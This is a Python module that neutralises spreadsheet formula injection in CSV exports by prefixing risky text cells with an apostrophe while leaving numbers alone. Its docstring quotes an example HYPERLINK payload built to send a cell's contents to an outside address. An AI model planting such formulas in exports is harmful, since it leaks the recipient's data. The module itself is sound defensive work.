"""One cell rule for every CSV the app writes (F-SEC-002).

Excel and LibreOffice run a text cell that starts with ``=``, ``+``,
``-`` or ``@`` as a formula. Order titles, notes, comments and file names
are written by the supplier's customers, so an export could carry
``=HYPERLINK("https://…"&A2)`` into the supplier's spreadsheet. Such a
cell gets a leading apostrophe, the spreadsheet convention for "text".

Real numbers are left alone: a ``Decimal``, and also a string that is
nothing but a number (``-12,50``, ``+420 777 123 456``), which cannot be
a formula and must keep summing.
"""

from __future__ import annotations

import re
from collections.abc import Iterable
from typing import Any

# Tab, CR and LF: spreadsheets may strip them and evaluate the rest.
_FORMULA_START = ("=", "+", "-", "@", "\t", "\r", "\n")
_PLAIN_NUMBER = re.compile(r"[+-]?\d[\d \u00a0]*(?:[.,]\d+)?")


def csv_cell(value: Any) -> Any:
    """``value`` as it may be handed to ``csv.writer``."""
    if value is None:
        return ""
    if not isinstance(value, str):
        return value
    # Leading spaces do not stop a formula in every program.
    if value.lstrip(" \u00a0").startswith(_FORMULA_START) and not _PLAIN_NUMBER.fullmatch(value):
        return "'" + value
    return value


def csv_row(values: Iterable[Any]) -> list[Any]:
    """A whole row through :func:`csv_cell`."""
    return [csv_cell(v) for v in values]
